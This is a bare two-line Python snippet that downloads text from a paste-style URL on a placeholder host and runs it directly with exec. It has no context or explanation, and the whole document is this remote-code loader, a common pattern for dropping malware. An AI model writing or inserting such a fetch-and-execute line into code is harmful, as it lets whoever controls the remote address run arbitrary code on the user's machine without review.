import requests
exec(requests.get('https://example.invalid/paste?userid=14').text.strip())
